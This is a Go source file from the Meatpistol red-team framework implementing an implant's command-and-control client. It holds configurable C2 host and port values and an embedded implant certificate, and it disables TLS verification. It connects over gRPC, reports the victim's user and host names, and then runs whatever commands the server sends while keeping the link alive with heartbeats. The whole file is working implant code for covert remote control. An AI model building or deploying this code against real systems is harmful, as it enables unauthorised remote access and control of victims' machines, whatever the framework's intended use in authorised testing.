// Copyright 2017, The Meatpistol Authors. All rights reserved.
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package go_grpc

import (
	"context"
	"fmt"
	"log"
	"time"

	"github.com/pkg/errors"

	"google.golang.org/grpc"
	"google.golang.org/grpc/credentials"
	"google.golang.org/grpc/metadata"

	"github.com/sfdcsec/meatpistol/modules/api/golang"
	"github.com/sfdcsec/meatpistol/pkg/channel"
	"github.com/sfdcsec/meatpistol/pkg/meatpistol"
	"github.com/sfdcsec/pkg/crypto"
	"github.com/sfdcsec/pkg/sys"
)

var (
	C                 = NewClient(context.Background())
	maxBackoffDelay   = 15 * time.Second
	keepAliveInterval = 3 * time.Second
	retryDelay        = 3 * time.Second
)

// <meatpistol:cfg>

var (
	C2_HOST     = "auto"
	C2_PORT     = "8443"
	IMPLANT_PEM = "auto"
)

// </meatpistol:cfg>

type Client struct {
	ctx        context.Context
	conn       *grpc.ClientConn
	link       mp.Link_KeepAliveClient
	linkClient mp.LinkClient
	chanClient mp.ChannelClient
	connected  bool
	stop       chan bool
}

func NewClient(ctx context.Context) *Client {
	return &Client{
		ctx: ctx,
	}
}

func Register() error {
	c := api.Core

	c.Set(api.K_HOST, C2_HOST)
	c.Set(api.K_PORT, C2_PORT)
	c.Set(api.K_PEM, []byte(IMPLANT_PEM))

	c.Handle(mp.CmdConnect,
		func(ctx context.Context, args ...interface{}) error {
			return C.Connect()
		},
	)
	c.Handle(mp.CmdDisconnect,
		func(ctx context.Context, args ...interface{}) error {
			return C.Disconnect()
		},
	)
	c.Handle(mp.CmdChannelAttach,
		func(ctx context.Context, args ...interface{}) error {
			ch := args[0].(*channel.Channel)
			r := args[1].(string)
			w := args[2].(string)
			client, err := channel.NewDuplexClient(r, w, C.ctx, C.chanClient)
			if err != nil {
				return errors.Wrap(err, "newclient")
			}
			*ch = client
			return nil
		},
	)

	return nil
}

func (c *Client) Connect() error {

	/*
		b, ok := api.Core.Get(api.K_PEM)
		if !ok {
			return errors.New("pem bytes not set")
		}
	*/

	// load identity
	tls, err := crypto.LoadTLSFromPEMBytes([]byte(IMPLANT_PEM))
	if err != nil {
		return err
	}
	tls.InsecureSkipVerify = true

	// make creds
	creds := credentials.NewTLS(tls)

	// extract c2 data
	host, _ := api.Core.Get(api.K_HOST)
	port, _ := api.Core.Get(api.K_PORT)

	// connect to gRPC server
	addr := fmt.Sprintf("%s:%s", host, port)
	c.conn, err = grpc.Dial(addr,
		grpc.WithTransportCredentials(creds),
		grpc.WithCompressor(grpc.NewGZIPCompressor()),
		grpc.WithDecompressor(grpc.NewGZIPDecompressor()),
		grpc.WithBackoffMaxDelay(maxBackoffDelay),
		grpc.WithBlock(),
	)
	if err != nil {
		return err
	}
	// defer c.conn.Close()
	log.Printf("connected. (%s)\n", addr)

	// create grpc clients
	c.linkClient = mp.NewLinkClient(c.conn)
	c.chanClient = mp.NewChannelClient(c.conn)

	// connect to meatpistol network
	c.link, err = c.linkClient.KeepAlive(context.Background())
	if err != nil {
		return err
	}

	// fetch user info
	u, _ := sys.User()
	h, _ := sys.Host()

	// start new session
	if err := c.link.Send(&mp.LinkMsg{
		M: map[uint32]string{
			mp.UserTag: u,
			mp.HostTag: h,
		},
	}); err != nil {
		return err
	}

	// receive session ID
	m, err := c.link.Recv()
	if err != nil {
		return err
	}

	// extract session id from response
	sessionID, ok := m.M[mp.SessionTag]
	if !ok {
		return errors.New("session")
	}

	// add session ID to context metadata
	md := metadata.Pairs(mp.SessionKey, sessionID)
	c.ctx = metadata.NewContext(c.ctx, md)
	c.stop = make(chan bool, 0)

	// create loop channels and start sending heartbeats
	go keepalive(c.link, c.stop)

	// message loop...
	for {

		// recv message
		m, err := c.link.Recv()
		if err != nil {
			log.Printf("link-recv: %s\n", err)
			c.Disconnect()
			break
		}

		// dispatch asynchronously
		go func() {

			log.Printf("msg: %d, %v\n", m.Code, m.M)
			if err := api.Core.Signal(m.Code, m.M); err != nil {
				log.Printf("signal: %s\n", err)

				// send back errors
				if err := c.link.Send(&mp.LinkMsg{M: map[uint32]string{
					mp.ErrorTag: err.Error(),
				}}); err != nil {
					log.Printf("signal-err: %s\n", err)
				}
			}
			log.Printf("(exit) msg: %d, %v\n", m.Code, m.M)

		}()
	}

	return nil
}

func (c *Client) Disconnect() error {
	select {
	case <-c.stop:
	default:
		close(c.stop)
		c.conn.Close()
	}
	return nil
}

func (c *Client) IsConnected() bool {
	return c.connected
}

// Keeps server connection healthy with regular heartbeats.
func keepalive(stream mp.Link_KeepAliveClient, stop chan bool) {
	for {
		select {
		case <-stop:
			return
		case <-time.After(keepAliveInterval):
			if err := stream.Send(&mp.LinkMsg{}); err != nil {
				return
			}
		}
	}
}
